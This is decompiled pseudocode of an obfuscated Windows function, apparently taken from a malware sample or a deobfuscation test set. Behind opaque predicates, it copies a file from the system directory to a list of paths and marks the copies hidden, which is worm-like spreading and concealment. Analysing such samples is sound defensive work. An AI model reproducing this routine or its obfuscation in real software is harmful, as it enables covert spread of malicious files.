extern char g_403424;
extern char g_403434;
extern char g_403440;
extern char g_403450;
extern char g_405000;
extern char g_420dd2a;
extern char g_4219ef5;
extern char g_4223924;
extern char g_4229159;
extern char g_42291dd;
extern char g_4286cf9;
extern char g_ff0000;

int VM_1()
{
    int tmp_106;  // tmp #106
    int tmp_70;  // tmp #70
    int tmp_342;  // tmp #342
    int tmp_518;  // tmp #518
    int tmp_463;  // tmp #463
    int tmp_512;  // tmp #512
    int tmp_743;  // tmp #743
    unsigned int v0;  // [bp-0x43c]
    unsigned int v1;  // [bp-0x418], Other Possible Types: unsigned int *
    unsigned int v2;  // [bp-0x416]
    unsigned int v3;  // [bp-0x414], Other Possible Types: unsigned int *, void*
    unsigned int v4;  // [bp-0x412]
    unsigned int v5;  // [bp-0x410], Other Possible Types: unsigned int *, void*
    void* v6;  // [bp-0x40c]
    char v7;  // [bp-0x408]
    char v8;  // [bp-0x308]
    char v9;  // [bp-0x208]
    char v10;  // [bp-0x108]
    unsigned int v12;  // eax

    GetSystemDirectoryA(&v8, 0x100);
    strcat(&v8, &g_403424);
    v6 = 0;
    while (true)
    {
        v3 = v6 * 4;
        v3 = &g_405000 + v3;
        v3 = *(v3);
        v1 = v3;
        v3 = ~(v1) & ~(v3);
        tmp_106 = v3;
        v5 = v3;
        v3 = [D] x86g_calculate_eflags_all(0x3<32>, t106, 0x0<32>, 0x0<32>) | 514 | 0x200000;
        tmp_70 = v3;
        v3 = v5;
        tmp_342 = ~(v3) | ~(v5);
        v3 = [D] x86g_calculate_eflags_all(0xf<32>, t342, 0x0<32>, 0x0<32>) | 514 | 0x200000;
        tmp_518 = v3;
        v5 = tmp_70;
        v3 = tmp_70;
        v5 = ~(v3) & ~(v5);
        v5 = 2069 & ~(v5);
        v3 = tmp_518;
        v3 = 2069 | ~(v3);
        v3 = ~(v3);
        v5 = v3 + v5;
        tmp_463 = v5;
        v4 = tmp_463;
        v2 = tmp_463;
        v4 = ~(v2) & ~(v4);
        v4 = 64 & ~(v4);
        v5 = v4 >> 6;
        v5 = -1 + v5;
        tmp_512 = v5;
        v3 = tmp_512;
        v1 = tmp_512;
        v3 = ~(v1) & ~(v3);
        v5 = ~(v3) | -69444484;
        v3 = v5;
        v5 = ~(v3) | ~(v5);
        v1 = tmp_512;
        v3 = ~(v1) | -69444616;
        v1 = v3;
        v3 = ~(v1) & ~(v3);
        v5 = v3 + v5;
        tmp_743 = v5;
        v0 = tmp_743;
        if (69758201 + !(((*((int *)(v0 - 4)) ^ v0) >> 1 ^ 1926897794) - 1173160510 << 1) != 69312245)
            break;
        memset(&v10, NULL, 0x100);
        memset(&v9, NULL, 0x100);
        memset(&v7, NULL, 0x100);
        strcpy(&v10, *((int *)((char *)&g_405000 + 0x4 * v6)));
        strcpy(&v9, *((int *)((char *)&g_405000 + 0x4 * v6)));
        strcat(&v10, &g_403434);
        strcat(&v9, &g_403440);
        v12 = CopyFileA(&v8, &v10, 0);
        v1 = v12;
        if (69262634 + (((~(*((int *)((-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6) & &g_42291dd | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6)) & &g_4229159) - 4)) ^ (-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 2097666)) >> 6) & 69374429 | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 2097666)) >> 6)) & 69374297)) ^ 348344350) + 449923737 << 8 & 0xff0000 | (~(*((int *)((-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6) & &g_42291dd | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6)) & &g_4229159) - 4)) ^ (-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 2097666)) >> 6) & 69374429 | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 2097666)) >> 6)) & 69374297)) ^ 348344350) + 449923737 >> 8 & 0xff00 | (~(*((int *)((-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6) & &g_42291dd | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6)) & &g_4229159) - 4)) ^ (-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 2097666)) >> 6) & 69374429 | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-1048, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 2097666)) >> 6)) & 69374297)) ^ 348344350) + 449923737 >> 24 & 255) >> 3) != 69351716)
        {
            sprintf(&v7, &g_403450);
            SetFileAttributesA(&v10, 8194);
            SetFileAttributesA(&v9, 8194);
        }
        v5 = v6 + 1;
        v6 = v5;
    }
    return 0;
}
